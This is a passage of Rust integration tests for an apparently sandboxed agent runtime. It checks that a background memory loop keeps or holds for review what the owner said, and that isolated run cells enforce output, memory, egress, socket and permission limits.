    config.memory.root = base.join("memory");
    // On this machine: it may read every message (#806).
    config.scheduler.model_endpoint = Some(String::from("http://localhost:11434/v1"));
    // The broker publishes the memory store's keys as it starts: this
    // process does, as the first test to ask.
    hatchling_broker::held_keys::publish(Box::new(MasterKey::generate().unwrap()));
    let key = MasterKey::generate().unwrap();
    let store = hatchling_broker::conversation_store::ConversationStore::of(&config, &key).unwrap();
    let said = hatchling_core::conversation::Conversation {
        earlier: Vec::new(),
        exchanges: vec![hatchling_core::conversation::ChatExchange {
            user: owner.to_owned(),
            assistant: String::from("Noted."),
        }],
    };
    assert!(store.keep_if(|| true, &said, None, None, None).unwrap());
    if due > 0 {
        keep_due(&config, due);
    }
    let seats = std::thread::scope(|scope| {
        let launcher = MemoryLauncher::new(
            CellLauncher::new(scope, &config, &key, env(&config, RUN_DEADLINE)),
            &config,
            &key,
        );
        assert!(launcher.start("ideas", false).is_err());
        let mut ended = Vec::new();
        let mut last = String::new();
        for _ in 0..runs {
            let mut run = launcher.start("memory", false).unwrap();
            if stop {
                run.stop();
            }
            let deadline = Instant::now() + RUN_DEADLINE + Duration::from_secs(10);
            let outcome = loop {
                if let Some(outcome) = run.poll() {
                    break outcome;
                }
                assert!(Instant::now() < deadline, "the seat never ended");
                std::thread::sleep(Duration::from_millis(50));
            };
            ended.push((outcome, run.tally(), run.applied()));
            last = format!("{run:?}");
        }
        (ended, [format!("{launcher:?}"), last])
    });
    assert!(run_dirs(&config.scheduler.run_root()).is_empty());
    let review = hatchling_broker::review_queue::list(&config.scheduler.owners(), &key).unwrap();
    (seats.0, seats.1, review)
}

/// WO-058, in a real cell: the memory loop's seat is launched with its
/// packet in its cell config, as `seat memory`, and what its cell says is
/// checked again, judged and applied. The fixture stands in for the
/// agent's seat: it keeps what the owner said, quoting the exchange it was
/// given. The next run reads only what's new: nothing it says is the
/// owner's, so nothing changes.
#[test]
fn the_memory_loops_seat_runs_in_its_cell_and_what_it_finds_is_applied() {
    use hatchling_broker::memory_apply::Applied;
    use hatchling_broker::memory_loop::Tally;
    use hatchling_scheduler::background::Outcome;
    if !guard_cell_available().unwrap() {
        return;
    }
    let (ended, told) = memory_seat("memory-seat", "My dog is called Rook.", false, 2);
    let applies = Tally {
        apply: 1,
        wait: 0,
        dropped: 0,
    };
    assert_eq!(
        ended,
        [
            (
                Outcome::Done,
                Some(applies),
                Some(Applied {
                    kept: 1,
                    answers: one_found(),
                    ..Applied::default()
                })
            ),
            (
                Outcome::Done,
                Some(Tally::default()),
                Some(Applied::default())
            ),
        ]
    );
    let [launcher, run] = told;
    assert!(launcher.starts_with("MemoryLauncher"), "{launcher}");
    assert!(
        run.starts_with("MemoryRun") && run.contains("stopped: false"),
        "{run}"
    );
}

/// WO-062, in a real cell: once the memory holds more than a run is shown,
/// the loop's run puts one card of memories the owner might forget on their
/// review, here those past their check day, as many as a card holds. It
/// forgets nothing itself.
#[test]
fn the_memory_loops_run_proposes_a_tidy_once_the_memory_outgrows_a_run() {
    use hatchling_core::ui::{ReviewKind, ReviewState, TidyWhy};
    use hatchling_scheduler::background::Outcome;
    if !guard_cell_available().unwrap() {
        return;
    }
    let (ended, _, review) =
        memory_seat_with("memory-tidy", "My dog is called Rook.", false, 1, 400);
    assert_eq!(ended.first().map(|run| run.0), Some(Outcome::Done));
    let tidies: Vec<_> = review
        .iter()
        .filter(|item| item.kind == ReviewKind::Tidy)
        .collect();
    let [tidy] = tidies.as_slice() else {
        unreachable!("not one tidy: {review:?}");
    };
    assert_eq!(tidy.state, ReviewState::Waiting);
    assert_eq!(
        tidy.candidates.len(),
        hatchling_broker::memory_tidy::MAX_CANDIDATES
    );
    assert!(
        tidy.candidates
            .iter()
            .all(|candidate| matches!(candidate.why, TidyWhy::Due { .. })
                && candidate.choice.is_none()
                && candidate.words.starts_with("Their locker at the gym"))
    );
}

/// WO-058, in a real cell: a seat stopped as it runs (a chat run started)
/// ends stopped, and one whose cell fails ends failed, each with no tally
/// and nothing done.
#[test]
fn a_memory_seat_stopped_or_failing_ends_so() {
    use hatchling_scheduler::background::Outcome;
    if !guard_cell_available().unwrap() {
        return;
    }
    let (stopped, _) = memory_seat("memory-seat-stop", "hang", true, 1);
    let (failed, _) = memory_seat("memory-seat-fail", "fail", false, 1);
    assert_eq!(stopped, [(Outcome::Stopped, None, None)]);
    assert_eq!(failed, [(Outcome::Failed, None, None)]);
}

/// A memory seat's broker: the owner said `owner` in the conversation
/// kept, memory has a store, and the keys are published.
fn seat_broker(name: &str, owner: &str) -> (common::TestDir, Config, MasterKey) {
    let base = base(name);
    let mut config = config(&base, &[]);
    config.scheduler.conversation = base.join("conversation");
    config.memory.root = base.join("memory");
    // On this machine: it may read every message (#806).
    config.scheduler.model_endpoint = Some(String::from("http://localhost:11434/v1"));
    hatchling_broker::held_keys::publish(Box::new(MasterKey::generate().unwrap()));
    let key = MasterKey::generate().unwrap();
    let store = hatchling_broker::conversation_store::ConversationStore::of(&config, &key).unwrap();
    let said = hatchling_core::conversation::Conversation {
        earlier: Vec::new(),
        exchanges: vec![hatchling_core::conversation::ChatExchange {
            user: owner.to_owned(),
            assistant: String::from("Noted."),
        }],
    };
    assert!(store.keep_if(|| true, &said, None, None, None).unwrap());
    (base, config, key)
}

/// Polls `run` until it ends.
fn ended(
    run: &mut impl hatchling_scheduler::background::Run,
) -> hatchling_scheduler::background::Outcome {
    let deadline = Instant::now() + RUN_DEADLINE + Duration::from_secs(10);
    loop {
        if let Some(outcome) = run.poll() {
            return outcome;
        }
        assert!(Instant::now() < deadline, "the seat never ended");
        std::thread::sleep(Duration::from_millis(50));
    }
}

/// WO-058, in a real cell: a run stopped after its cell answered, but
/// before the broker read the answer, applies nothing of it.
#[test]
fn a_memory_seat_stopped_after_its_cell_answered_applies_nothing() {
    use hatchling_broker::memory_seat::MemoryLauncher;
    use hatchling_scheduler::background::{Launcher as _, Outcome, Run as _};
    if !guard_cell_available().unwrap() {
        return;
    }
    let (_base, config, key) = seat_broker("memory-seat-late-stop", "My dog is called Rook.");
    let (outcome, applied) = std::thread::scope(|scope| {
        let launcher = MemoryLauncher::new(
            CellLauncher::new(scope, &config, &key, env(&config, RUN_DEADLINE)),
            &config,
            &key,
        );
        let mut run = launcher.start("memory", false).unwrap();
        // The fixture answers at once: by now its cell has ended.
        std::thread::sleep(Duration::from_secs(3));
        run.stop();
        (ended(&mut run), run.applied())
    });
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_secs();
    let kept = hatchling_broker::memory_keep::recalled(&config, now).unwrap();
    assert_eq!((outcome, applied), (Outcome::Stopped, None));
    assert!(kept.is_empty(), "{kept:?}");
}

/// WO-058, in a real cell: a conversation that read from outside, and a new
/// one started while the loop reads it, is still the one the loop read.
/// What it keeps from it waits for the owner.
#[test]
fn a_new_conversation_during_a_memory_run_doesnt_clean_what_it_read() {
    use hatchling_broker::memory_apply::Applied;
    use hatchling_broker::memory_seat::MemoryLauncher;
    use hatchling_scheduler::background::{Launcher as _, Outcome};
    if !guard_cell_available().unwrap() {
        return;
    }
    let (_base, config, key) = seat_broker("memory-seat-taint", "slow My dog is called Rook.");
    let store = hatchling_broker::conversation_store::ConversationStore::of(&config, &key).unwrap();
    assert!(store.taint_if(|| true).unwrap());
    let (outcome, applied) = std::thread::scope(|scope| {
        let launcher = MemoryLauncher::new(
            CellLauncher::new(scope, &config, &key, env(&config, RUN_DEADLINE)),
            &config,
            &key,
        );
        let mut run = launcher.start("memory", false).unwrap();
        // The owner starts a new conversation while the seat reads.
        store.start_new(|| {}).unwrap();
        assert!(!store.tainted().unwrap(), "the new one is clean");
        (ended(&mut run), run.applied())
    });
    assert_eq!(outcome, Outcome::Done);
    assert_eq!(
        applied,
        Some(Applied {
            waiting: 1,
            answers: one_found(),
            ..Applied::default()
        })
    );
}

/// #797, in a real cell: what the owner said in a conversation that read
/// from outside, before they started a new one and before the loop ran, is
/// still read. It's still from outside, so what's kept of it waits for the
/// owner, and once read it's let go.
#[test]
fn a_conversation_started_anew_before_the_loop_runs_is_still_read() {
    use hatchling_broker::memory_apply::Applied;
    use hatchling_broker::memory_seat::MemoryLauncher;
    use hatchling_scheduler::background::{Launcher as _, Outcome};
    if !guard_cell_available().unwrap() {
        return;
    }
    let (_base, config, key) = seat_broker("memory-seat-aside", "My dog is called Rook.");
    let store = hatchling_broker::conversation_store::ConversationStore::of(&config, &key).unwrap();
    assert!(store.taint_if(|| true).unwrap());
    store.start_new(|| {}).unwrap();
    assert!(!store.tainted().unwrap(), "the new one is clean");
    assert_eq!(store.for_loop().unwrap().len(), 1, "set aside");
    let (outcome, applied) = std::thread::scope(|scope| {
        let launcher = MemoryLauncher::new(
            CellLauncher::new(scope, &config, &key, env(&config, RUN_DEADLINE)),
            &config,
            &key,
        );
        let mut run = launcher.start("memory", false).unwrap();
        (ended(&mut run), run.applied())
    });
    assert_eq!(outcome, Outcome::Done);
    assert_eq!(
        applied,
        Some(Applied {
            waiting: 1,
            answers: one_found(),
            ..Applied::default()
        })
    );
    assert_eq!(store.for_loop().unwrap(), Vec::new(), "read, and let go");
}

/// #1458, in real cells: on a night when one conversation read from outside
/// and is still open, what the owner said in another is kept, and what they
/// said in that one waits, found by a run right after.
#[test]
fn a_night_keeps_from_the_clean_conversation_and_waits_with_the_other() {
    use hatchling_broker::memory_apply::{Applied, state};
    use hatchling_broker::memory_seat::MemoryLauncher;
    use hatchling_scheduler::background::{Launcher as _, Outcome, Run as _};
    if !guard_cell_available().unwrap() {
        return;
    }
    let (_base, config, key) = seat_broker("memory-seat-night", "My dog is called Rook.");
    let store = hatchling_broker::conversation_store::ConversationStore::of(&config, &key).unwrap();
    store.start_new(|| {}).unwrap();
    let other = hatchling_core::conversation::Conversation {
        earlier: Vec::new(),
        exchanges: vec![hatchling_core::conversation::ChatExchange {
            user: String::from("My cat is called Pepper."),
            assistant: String::from("The page says so too."),
        }],
    };
    assert!(store.keep_if(|| true, &other, None, None, None).unwrap());
    assert!(store.taint_if(|| true).unwrap());
    let runs = std::thread::scope(|scope| {
        let launcher = MemoryLauncher::new(
            CellLauncher::new(scope, &config, &key, env(&config, RUN_DEADLINE)),
            &config,
            &key,
        );
        [(); 2].map(|()| {
            let mut run = launcher.start("memory", false).unwrap();
            (ended(&mut run), run.applied(), run.more())
        })
    });
    let kept = Applied {
        kept: 1,
        answers: one_found(),
        ..Applied::default()
    };
    let waiting = Applied {
        waiting: 1,
        answers: one_found(),
        ..Applied::default()
    };
    assert_eq!(
        runs,
        [
            (Outcome::Done, Some(kept), true),
            (Outcome::Done, Some(waiting), false)
        ]
    );
    // The page tells of both.
    let after = state(&config.scheduler, &key).unwrap();
    assert_eq!((after.applied.kept, after.applied.waiting), (1, 1));
    assert_eq!((after.read_to, after.waiting), (Some(1), Vec::new()));
}

/// #799, in a real cell: a window whose output is refused run after run is
/// skipped on the third, and what's said after it is read. One whose step
/// hands nothing back is never skipped: a model that's down isn't the
/// window's doing.
#[test]
fn a_memory_window_refused_too_often_is_skipped() {
    use hatchling_broker::memory_apply::{MAX_FAILED_RUNS, state};
    use hatchling_broker::memory_seat::MemoryLauncher;
    use hatchling_scheduler::background::{Launcher as _, Outcome};
    if !guard_cell_available().unwrap() {
        return;
    }
    for (said, skips) in [("refuse", true), ("unfinished", false)] {
        let (_base, config, key) = seat_broker(&format!("memory-seat-{said}"), said);
        // Set aside by a new conversation (#797): a skip lets it go.
        let store =
            hatchling_broker::conversation_store::ConversationStore::of(&config, &key).unwrap();
        store.start_new(|| {}).unwrap();
        let outcomes = std::thread::scope(|scope| {
            let launcher = MemoryLauncher::new(
                CellLauncher::new(scope, &config, &key, env(&config, RUN_DEADLINE)),
                &config,
                &key,
            );
            let mut outcomes = Vec::new();
            for _ in 0..=MAX_FAILED_RUNS {
                let mut run = launcher.start("memory", false).unwrap();
                // What's still set aside as each run ends.
                outcomes.push((ended(&mut run), store.for_loop().unwrap().len()));
            }
            outcomes
        });
        let kept = state(&config.scheduler, &key).unwrap();
        let runs = usize::try_from(MAX_FAILED_RUNS).unwrap();
        if skips {
            let mut want = vec![(Outcome::Failed, 1); runs - 1];
            want.push((Outcome::Failed, 0));
            want.push((Outcome::NothingNew, 0));
            assert_eq!(outcomes, want, "{said}: skipped on the last, and let go");
            assert_eq!(kept.read_to, Some(0), "{said}");
            assert_eq!(kept.skipped.len(), 1, "{said}");
            // What the owner says next is read.
            let exchange = |user: &str| hatchling_core::conversation::ChatExchange {
                user: user.to_owned(),
                assistant: String::from("Noted."),
            };
            let next = hatchling_core::conversation::Conversation {
                earlier: Vec::new(),
                exchanges: vec![exchange(said), exchange("My dog is called Rook.")],
            };
            assert!(store.keep_if(|| true, &next, None, None, None).unwrap());
            let applied = std::thread::scope(|scope| {
                let launcher = MemoryLauncher::new(
                    CellLauncher::new(scope, &config, &key, env(&config, RUN_DEADLINE)),
                    &config,
                    &key,
                );
                let mut run = launcher.start("memory", false).unwrap();
                (ended(&mut run), run.applied())
            });
            assert_eq!(
                applied,
                (
                    Outcome::Done,
                    Some(hatchling_broker::memory_apply::Applied {
                        kept: 1,
                        answers: one_found(),
                        ..hatchling_broker::memory_apply::Applied::default()
                    })
                )
            );
            let after = state(&config.scheduler, &key).unwrap();
            assert_eq!(after.read_to, Some(1));
            assert_eq!(after.skipped, kept.skipped, "still told");
        } else {
            assert_eq!(
                outcomes,
                vec![(Outcome::Failed, 1); runs + 1],
                "{said}: never skipped, still set aside"
            );
            assert_eq!((kept.read_to, kept.failing), (None, None), "{said}");
            assert!(kept.skipped.is_empty(), "{said}");
        }
    }
}

/// #804, in a real cell: a seat's output at exactly its budget, made of
/// what its ending escapes most, is printed within a run's output bound
/// and read whole by the broker.
#[test]
fn a_seats_output_at_its_budget_is_read_whole() {
    use hatchling_broker::memory_seat::MemoryLauncher;
    use hatchling_scheduler::background::{Launcher as _, Outcome};
    if !guard_cell_available().unwrap() {
        return;
    }
    let (_base, config, key) = seat_broker("memory-seat-long", "long");
    let (outcome, tally) = std::thread::scope(|scope| {
        let launcher = MemoryLauncher::new(
            CellLauncher::new(scope, &config, &key, env(&config, RUN_DEADLINE)),
            &config,
            &key,
        );
        let mut run = launcher.start("memory", false).unwrap();
        (ended(&mut run), run.tally())
    });
    assert_eq!(outcome, Outcome::Done, "read, not refused as too long");
    // Every claim was read and judged: the fixture fits two.
    let tally = tally.unwrap();
    assert_eq!(tally.apply + tally.wait + tally.dropped, 2, "{tally:?}");
}

/// #807, in a real cell: on a model whose declared window can't hold the
/// seat's step, the loop doesn't run, and what's unread stays unread; on
/// one whose window can, it reads and keeps.
#[test]
fn a_window_too_small_for_the_seat_runs_nothing() {
    use hatchling_broker::memory_apply::state;
    use hatchling_broker::memory_seat::MemoryLauncher;
    use hatchling_scheduler::background::{Launcher as _, Outcome};
    if !guard_cell_available().unwrap() {
        return;
    }
    for (window, ran) in [(8_192, Outcome::NothingNew), (32_768, Outcome::Done)] {
        let (_base, mut config, key) = seat_broker(
            &format!("memory-seat-window-{window}"),
            "My dog is called Rook.",
        );
        config.scheduler.model_context_window = Some(window);
        let outcome = std::thread::scope(|scope| {
            let launcher = MemoryLauncher::new(
                CellLauncher::new(scope, &config, &key, env(&config, RUN_DEADLINE)),
                &config,
                &key,
            );
            let mut run = launcher.start("memory", false).unwrap();
            ended(&mut run)
        });
        let read_to = state(&config.scheduler, &key).unwrap().read_to;
        assert_eq!(outcome, ran, "{window}");
        assert_eq!(read_to, (ran == Outcome::Done).then_some(0), "{window}");
    }
}

/// #831, in a real cell: a seat reaches its model's server through the
/// broker, and nowhere else, when the operator's egress grants the server.
/// Without that grant it reaches nothing, and its run fails.
#[test]
fn a_seat_reaches_its_model_and_nothing_else() {
    use hatchling_broker::memory_seat::MemoryLauncher;
    use hatchling_scheduler::background::{Launcher as _, Outcome};
    if !guard_cell_available().unwrap() {
        return;
    }
    for (granted, ran) in [(true, Outcome::Done), (false, Outcome::Failed)] {
        let (_base, mut config, key) =
            seat_broker(&format!("memory-seat-reach-{granted}"), "reach");
        config.egress.allowlist =
            hatchling_broker::EgressAllowlist::new("internal:localhost:11434");
        if granted {
            config.egress.grants = vec![String::from("localhost:11434")];
        }
        let outcome = std::thread::scope(|scope| {
            let launcher = MemoryLauncher::new(
                CellLauncher::new(scope, &config, &key, env(&config, RUN_DEADLINE)),
                &config,
                &key,
            );
            let mut run = launcher.start("memory", false).unwrap();
            ended(&mut run)
        });
        assert_eq!(outcome, ran, "granted: {granted}");
    }
}

#[test]
fn a_run_that_never_connects_still_ends_and_cleans_up() {
    if !guard_cell_available().unwrap() {
        return;
    }
    let base = base("noconnect");
    let config = config(&base, &[]);
    let key = MasterKey::generate().unwrap();
    std::thread::scope(|scope| {
        let launcher = CellLauncher::new(scope, &config, &key, env(&config, RUN_DEADLINE));
        // Its session was left waiting to accept; ending the run ends it.
        assert_eq!(run_to_end(&launcher, "noconnect"), Ok(String::new()));
    });
    assert!(run_dirs(&config.scheduler.run_root()).is_empty());
}

#[test]
fn an_answer_is_bounded_exactly_and_past_that_it_says_it_was_cut() {
    if !guard_cell_available().unwrap() {
        return;
    }
    let base = base("flood");
    let config = config(&base, &[]);
    let key = MasterKey::generate().unwrap();
    let bound = hatchling_broker::run_launcher::MAX_RUN_OUTPUT_BYTES;
    std::thread::scope(|scope| {
        let launcher = CellLauncher::new(scope, &config, &key, env(&config, RUN_DEADLINE));
        assert_eq!(
            run_to_end(&launcher, &format!("flood:{bound}")).map(|out| out.len()),
            Ok(bound),
            "exactly the bound is kept whole"
        );
        let over = run_to_end(&launcher, &format!("flood:{}", bound + 1)).unwrap();
        // One unbroken word, which is never cut, so the line is all there is.
        let line =
            "[Cut here by Hatchling: this answer was longer than 16 KB, too long to show whole.]";
        assert!(over == line, "{} bytes", over.len());
    });
}

/// A cell that takes more memory than there is for it, in a small cgroup of
/// its own: the kernel stops it, and the run says why (#1335). The next one
/// fits, and answers. Run by
/// `cgroups_are_removed_after_scheduled_timeout_and_cancellation`, as it's
/// only in that small cgroup that it can run out.
#[test]
fn a_run_that_fills_its_memory_is_told_as_that() {
    if std::env::var_os("HATCHLING_CELL_CGROUP").is_none() || !guard_cell_available().unwrap() {
        return;
    }
    let base = base("fill");
    let config = config(&base, &[]);
    let key = MasterKey::generate().unwrap();
    std::thread::scope(|scope| {
        let launcher = CellLauncher::new(scope, &config, &key, env(&config, RUN_DEADLINE));
        let over = run_to_end(&launcher, &format!("fill:{}", 1 << 29));
        assert_eq!(over, Err(String::from("the run ran out of memory")));
        let fits = run_to_end(&launcher, &format!("fill:{}", 1 << 24));
        assert_eq!(fits, Ok(format!("held {}", 1 << 24)));
    });
}

#[test]
fn one_run_cannot_reach_another_run_s_socket() {
    if !guard_cell_available().unwrap() {
        return;
    }
    let base = base("isolation");
    let config = config(&base, &[]);
    let key = MasterKey::generate().unwrap();
    let request = |task: &str| RunRequest {
        schedule_id: String::from("s"),
        task: task.to_owned(),
        grants: vec![send()],
        due: ts("2026-09-21T12:01:00Z"),
        missed: false,
        channel: String::from("local"),
        depth: 0,
        event: None,
        space: None,
        feed: None,
        chat: false,
        side: None,
        keeps_running: false,
        history: Vec::new(),
        earlier: Vec::new(),
        records: Vec::new(),
        schedules_said: Vec::new(),
        by: hatchling_scheduler::TaskBy::Another,
        past: hatchling_scheduler::Past::Shared,
    };
    std::thread::scope(|scope| {
        let launcher = CellLauncher::new(scope, &config, &key, env(&config, RUN_DEADLINE));
        let mut first = launcher.launch(request("hang")).unwrap();
        let dirs = run_dirs(&config.scheduler.run_root());
        // No run binds one (WO-007), so one is bound here, where a run's
        // would be: reached from outside, and not from the other run's cell.
        let other = dirs.first().unwrap().join("broker.sock");
        let _listener = std::os::unix::net::UnixListener::bind(&other).unwrap();
        assert!(std::os::unix::net::UnixStream::connect(&other).is_ok());
        let task = format!("connect:{} connect:/sock/broker.sock", other.display());
        let mut second = launcher.launch(request(&task)).unwrap();
        let deadline = Instant::now() + RUN_DEADLINE;
        let outcome = loop {
            if let Some(outcome) = second.poll() {
                break outcome;
            }
            assert!(Instant::now() < deadline, "the second run never finished");
            std::thread::sleep(Duration::from_millis(50));
        };
        let text = outcome.unwrap();
        assert!(
            text.lines()
                .any(|line| line == format!("connect:{}=NotFound", other.display())),
            "the first run's socket is not in the second run's cell:\n{text}"
        );
        assert!(
            text.lines()
                .any(|line| line == "connect:/sock/broker.sock=NotFound"),
            "and it has no socket of its own, only its connection:\n{text}"
        );
        let shown = format!("{launcher:?}");
        assert!(shown.starts_with("CellLauncher { env: RunEnv {"), "{shown}");
        let shown = format!("{first:?}");
        assert!(shown.starts_with("CellRun { run_dir: "), "{shown}");
        assert!(shown.contains("done: false"), "{shown}");
        drop(first.poll());
        drop(first);
    });
    assert!(
        run_dirs(&config.scheduler.run_root()).is_empty(),
        "both run dirs are gone"
    );
}

///, in a real cell: the run asks through its own socket. Its
/// follow-up may hold only what the run holds, it gets one, and it can
/// register no hook. The follow-up then fires through the same launcher,
/// one deeper.
#[test]
fn a_run_asks_for_its_followup_through_its_own_connection_within_its_own_grants() {
    if !guard_cell_available().unwrap() {
        return;
    }
    let base = base("followup");
    // The creator may create goals; the schedule gives its run only
    // channel-send.
    let config = config(&base, &[GoalsAction::GoalCreate]);
    let key = MasterKey::generate().unwrap();
    let id = every_minute(
        &config,
        &key,
        "followup-pump followup:600 followup:60 hook",
        vec![send()],
        "2026-09-21T12:00:30Z",
    );
    let (hub, received) = hub_with_client();
    std::thread::scope(|scope| {
        let launcher = CellLauncher::new(scope, &config, &key, env(&config, RUN_DEADLINE));
        let mut dispatcher = Dispatcher::default();
        let now = ts("2026-09-21T12:01:01Z");
        let all = tick_until(
            || dispatch_once(&mut dispatcher, &config, &key, Some(&hub), &launcher, now).unwrap(),
            |all| !all.delivered.is_empty() || !all.parked.is_empty(),
        );
        assert_eq!(all.delivered, std::slice::from_ref(&id), "{all:?}");
    });
    let first = received
        .lock()
        .unwrap()
        .first()
        .map(|m| m.text.clone())
        .unwrap_or_default();
    for line in [
        "depth=0 event=",
        "followup-pump=Schedule(Refused { reason: ExceedsGrants })",
        "followup:60=Schedule(Refused { reason: FollowupTaken })",
        "hook=Hook(Denied)",
    ] {
        assert!(
            first.lines().any(|seen| seen == line),
            "{line:?} not in:\n{first}"
        );
    }
    assert!(
        first
            .lines()
            .any(|seen| seen.starts_with("followup:600=Schedule(Created { id: \"sch-")),
        "{first}"
    );
    // Stored as a one-shot, one deeper, with only the run's grant.
    let store = SealedScheduleStore::new(&config.scheduler.root, &key);
    let next = store
        .load()
        .unwrap()
        .into_iter()
        .find(|schedule| schedule.id != id)
        .unwrap();
    assert_eq!(next.task, "next");
    assert_eq!(next.depth, 1);
    assert_eq!(next.grants, [send()]);
    assert!(matches!(next.when, ScheduleSpec::Once { .. }));
    // Its parent is cancelled; the follow-up fires on its own.
    assert_eq!(
        agent_schedule_op(
            &config,
            &key,
            &ScheduleOp::Cancel { id },
            ts("2026-09-21T12:02:00Z")
        ),
        ScheduleResult::Cancelled
    );
    std::thread::scope(|scope| {
        let launcher = CellLauncher::new(scope, &config, &key, env(&config, RUN_DEADLINE));
        let mut dispatcher = Dispatcher::default();
        let due = Timestamp::from_second(next.next_due).unwrap();
        let all = tick_until(
            || dispatch_once(&mut dispatcher, &config, &key, Some(&hub), &launcher, due).unwrap(),
            |all| !all.delivered.is_empty() || !all.parked.is_empty(),
        );
        assert_eq!(all.launched, [(next.id.clone(), false)]);
        assert_eq!(all.removed, std::slice::from_ref(&next.id), "a one-shot");
        assert_eq!(all.delivered, std::slice::from_ref(&next.id), "{all:?}");
    });
    let second = received
        .lock()
        .unwrap()
        .get(1)
        .map(|m| m.text.clone())
        .unwrap_or_default();
    assert!(
        second.lines().any(|seen| seen == "depth=1 event="),
        "the broker's depth, in the cell:\n{second}"
    );
    assert!(store.load().unwrap().is_empty());
    assert!(run_dirs(&config.scheduler.run_root()).is_empty());
}

/// A scheduled run of `task` for the schedule `id`, due `due`, sending on
/// the local channel and nothing else.
fn scheduled(id: &str, task: String, due: Timestamp) -> RunRequest {
    RunRequest {
        schedule_id: id.to_owned(),
        task,
        grants: vec![send()],
        due,
        missed: false,
        channel: String::from("local"),
        depth: 0,
        event: None,
        space: None,
        feed: None,
        chat: false,
        side: None,
        keeps_running: false,
        history: Vec::new(),
        earlier: Vec::new(),
        records: Vec::new(),
        schedules_said: Vec::new(),
        by: hatchling_scheduler::TaskBy::Another,
        past: hatchling_scheduler::Past::Shared,
    }
}

///, in a real cell: a space task's run session is that task run,
/// bound by the broker to its one space. Through its own socket it can
/// join and read its space; another space, creating spaces, and grants
/// outside its own are all refused. An ordinary run has no spaces at all.
#[test]
fn a_space_tasks_run_uses_its_own_space_and_nothing_outside_it() {
    if !guard_cell_available().unwrap() {
        return;
    }
    let base = base("space");
    let mut config = config(&base, &[GoalsAction::GoalCreate]);
    config.spaces = SpaceConfig {
        root: base.join("spaces"),
        bound: None,
        device_socket: None,
    };
    let key = MasterKey::generate().unwrap();
    let owner = SpaceSession {
        principal: Principal::Agent {
            uid: mapped_agent_uid(),
        },
        pin: SessionPin {
            session: String::from("space-run-owner"),
            peer: PeerPin {
                uid: mapped_agent_uid(),
                pid: 1,
            },
        },
    };
    let now = Timestamp::now();
    let ask = |op: SpaceOp| handle_space_op(&config, &key, &owner, &op, now);
    let space_with = |value: &str| {
        let SpaceResult::Created { space } = ask(SpaceOp::Create {
            name: String::from("room"),
            grants: vec![send()],
        }) else {
            return String::from("not created");
        };
        let SpaceResult::Admitted { ticket, .. } = ask(SpaceOp::Join {
            space: space.clone(),
        }) else {
            return String::from("not admitted");
        };
        let stored = ask(SpaceOp::Put {
            space: space.clone(),
            ticket,
            key: String::from("plan"),
            value: value.to_owned(),
        });
        assert_eq!(stored, SpaceResult::Stored);
        space
    };
    let mine = space_with("water at six");
    let theirs = space_with("not for this run");
    let task = format!("space:{mine}:plan space:{theirs}:plan space-create goal-create");
    let request = |space: Option<String>| RunRequest {
        space,
        ..scheduled("sch-space", task.clone(), now)
    };
    std::thread::scope(|scope| {
        let launcher = CellLauncher::new(scope, &config, &key, env(&config, RUN_DEADLINE));
        let finish = |request: RunRequest| {
            let mut run = launcher.launch(request).unwrap();
            let deadline = Instant::now() + RUN_DEADLINE;
            loop {
                if let Some(outcome) = run.poll() {
                    return outcome.unwrap();
                }
                assert!(Instant::now() < deadline, "the run never finished");
                std::thread::sleep(Duration::from_millis(50));
            }
        };
        let bound = finish(request(Some(mine.clone())));
        for expected in [
            format!(r#"space:{mine}:plan=Space(Value {{ value: "water at six" }})"#),
            format!("space:{theirs}:plan=Space(Refused {{ reason: NoSuchSpace }})"),
            String::from("space-create=Space(Refused { reason: NotAllowed })"),
            String::from("goal-create=Goals(Denied)"),
        ] {
            assert!(
                bound.lines().any(|line| line == expected),
                "missing {expected:?} in:\n{bound}"
            );
        }
        let plain = finish(request(None));
        for expected in [
            format!("space:{mine}:plan=Space(Denied)"),
            format!("space:{theirs}:plan=Space(Denied)"),
        ] {
            assert!(
                plain.lines().any(|line| line == expected),
                "missing {expected:?} in:\n{plain}"
            );
        }
    });
}

/// A schedule op as an agent session sends it: every one these tests
/// make.
fn agent_schedule_op(
    config: &Config,
    key: &MasterKey,
    op: &ScheduleOp,
    now: Timestamp,
) -> ScheduleResult {
    handle_schedule_op(config, key, op, now, hatchling_scheduler::Creator::Agent)
}

#[test]
fn dropping_a_running_cell_cancels_it_and_cleans_its_resources() {
    if !guard_cell_available().unwrap() {
        return;
    }
    let base = base("cancel");
    let config = config(&base, &[]);
    let key = MasterKey::generate().unwrap();
    std::thread::scope(|scope| {
        let launcher = CellLauncher::new(scope, &config, &key, env(&config, RUN_DEADLINE));
        let run = launcher
            .launch(RunRequest {
                schedule_id: String::from("cancel"),
                task: String::from("hang"),
                grants: vec![send()],
                due: ts("2026-09-21T12:01:00Z"),
                missed: false,
                channel: String::from("local"),
                depth: 0,
                event: None,
                space: None,
                feed: None,
                chat: false,
                side: None,
                keeps_running: false,
                history: Vec::new(),
                earlier: Vec::new(),
                records: Vec::new(),
                schedules_said: Vec::new(),
                by: hatchling_scheduler::TaskBy::Another,
                past: hatchling_scheduler::Past::Shared,
            })
            .unwrap();
        assert_eq!(run_dirs(&config.scheduler.run_root()).len(), 1);
        // Wait until the helper has actually constructed a cell before
        // cancellation; cancelling only the launch would miss its cleanup.
        if let Some(parent) = std::env::var_os("HATCHLING_CELL_CGROUP") {
            let deadline = Instant::now() + Duration::from_secs(10);
            loop {
                let nested = std::fs::read_dir(hatchling_sys::cgroup::together(Path::new(&parent)))
                    .into_iter()
                    .flatten()
                    .filter_map(Result::ok)
                    .filter(|entry| entry.file_type().is_ok_and(|kind| kind.is_dir()))
                    .any(|entry| {
                        std::fs::read_dir(entry.path())
                            .unwrap()
                            .filter_map(Result::ok)
                            .any(|entry| {
                                entry.file_type().is_ok_and(|kind| kind.is_dir())
                                    && std::fs::read_to_string(entry.path().join("pids.current"))
                                        .ok()
                                        .and_then(|value| value.trim().parse::<u64>().ok())
                                        .is_some_and(|count| count >= 3)
                            })
                    });
                if nested {
                    break;
                }
                assert!(
                    Instant::now() < deadline,
                    "helper never created its cell cgroup"
                );
                std::thread::sleep(Duration::from_millis(10));
            }
        }
        drop(run);
        // Correct cancellation already removed the socket. Rescue only a
        // broken destructor, after dropping the run, before scope joins.
    });
    assert!(run_dirs(&config.scheduler.run_root()).is_empty());
}

#[test]
fn cgroups_are_removed_after_scheduled_timeout_and_cancellation() -> Result<(), String> {
    common::cgroup_lifecycle_cases(
        "scheduled",
        &[
            "a_hung_run_blocks_the_next_fire_until_the_timeout_reaps_it",
